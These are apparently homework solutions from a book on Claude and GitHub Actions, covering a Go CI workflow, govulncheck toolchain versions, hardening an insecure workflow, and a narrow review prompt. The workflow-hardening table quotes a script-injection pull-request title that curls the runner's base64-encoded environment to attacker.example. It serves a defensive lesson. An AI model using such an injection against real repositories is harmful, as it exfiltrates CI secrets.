# 32. Claude on GitHub — Homework solutions

The solution files are in `exercises/32/homework/solutions/`.

## Problem 1 — Explain the CI workflow

**Worked solution.** The workflow runs on pushes to `main` and on pull
requests, with a token that can only read. It checks out the code,
installs the newest Go 1.26 patch release, and runs four checks in
order; the first one that fails stops the job.

A pull request with an unformatted `.go` file fails at **Formatting**,
the first check. `gofmt -l .` prints the names of the files it would
change, and `test -z` fails because that output is not empty. Run
locally, with a stray space in `handlers.go`:

    handlers.go
    exit=1

In the Actions log the step shows `handlers.go` and then the failure of
the `test` command with exit code 1. Vet, Test and Known vulnerabilities
do not run, so a formatting mistake can hide a test failure until it is
fixed. Run `gofmt -w .` and push again. The PostToolUse hook in
[Chapter 33](33-extending-claude-code.html) runs `gofmt` after every
edit Claude makes, so this does not happen in the first place.

**Common mistakes.** Thinking `permissions: contents: read` stops
`go test` from writing files. It limits the GitHub token, not the file
system of the runner.

## Problem 2 — The toolchain

**How to think about it.** `govulncheck` checks the standard library of
the Go version that runs it, and the modules in `go.mod`. The modules
are the same locally and in CI. The Go version is not: `go.mod` says
`go 1.26.0`, which is the *minimum* version, and each machine uses
whatever 1.26 (or newer) it has installed. CI uses `"1.26.x"` with
`check-latest: true`: the newest patch. A laptop that has not been
updated is behind.

**Worked solution.** Make the local run use a current toolchain:

```bash
go version
GOTOOLCHAIN=go1.26.12 go run golang.org/x/vuln/cmd/govulncheck@v1.11.0 ./...
```

Output on the machine used for the book:

    go version go1.26.8 linux/amd64
    No vulnerabilities found.

Then update your installed Go, so that the binaries you build for
release use it too. Replace `go1.26.12` with the newest patch release
when you read this.

Adding a `toolchain go1.26.12` line to `go.mod` would also work, and is
a reasonable choice for a team. The problem said not to change `go.mod`,
and it is a decision for the project, not a fix for one machine.

## Problem 3 — Fix this workflow

**Worked solution.** The problems in `03-fix-this.yml`:

| Line | Problem | What an attacker can do |
|---|---|---|
| `on: pull_request_target` | Runs in the context of the base repository, with its secrets and a write token, also for pull requests from forks | Everything below runs with those rights |
| `checkout` with `ref: ...head.sha` | Checks out the code of the pull request | Combined with the line above: a stranger's code runs with your secrets |
| `go test ./...` | Runs that code | A test file in the pull request can read `DEPLOY_KEY` from the environment of a step, or the token, and send it anywhere |
| `echo "... ${{ secrets.DEPLOY_KEY }}"` | Writes a secret to the log | Masking covers the exact value only; anyone with read access to the logs is one transformation away from it. A test needs no deploy key at all |
| `echo "Testing ${{ github.event.pull_request.title }}"` | The title is pasted into the shell script before it runs | A title such as `x"; curl https://attacker.example/$(env | base64 -w0) #` runs a command: script injection |
| no `permissions:` | The token gets the repository's default rights | More damage from any of the above |

The safe version, `exercises/32/homework/solutions/03-fix-this.yml`:

- uses `pull_request`, which runs a fork's code without secrets and with a
  read-only token;
- checks out the default ref of the event, without `ref:`;
- sets `permissions: contents: read`;
- removes the deploy key, which has no place in a test job;
- passes the title through an environment variable, so the shell sees it
  as data:

```yaml
      - name: Show the pull request title
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: echo "Testing $TITLE"
```

**Common mistakes.** Fixing the trigger and keeping the `${{ }}` in the
`run:` line. Script injection works with `pull_request` too; it then
runs without secrets, but it still runs.

## Challenge — A review prompt

One possible prompt:

```text
Review pull request #N against the "Rules" section of CLAUDE.md only.
For each rule, check the diff of this pull request (not the whole
repository). For every rule the diff breaks, write one finding: the rule,
file:line, the code that breaks it, and the smallest change that would
follow it. Do not report anything that is not a broken rule, including
style, naming or possible improvements. If no rule is broken, write
exactly "No rule broken." Post the result as one comment.
```

Why narrow is better: a broad "review this PR" gives a list that mixes
real problems with preferences, and its length changes from run to run.
After a few such reviews people stop reading them. A review limited to
written rules gives findings that are easy to check (the rule is in
`CLAUDE.md`, the line is in the diff) and an empty result that means
something. Correctness and security reviews are separate jobs with their
own prompts.
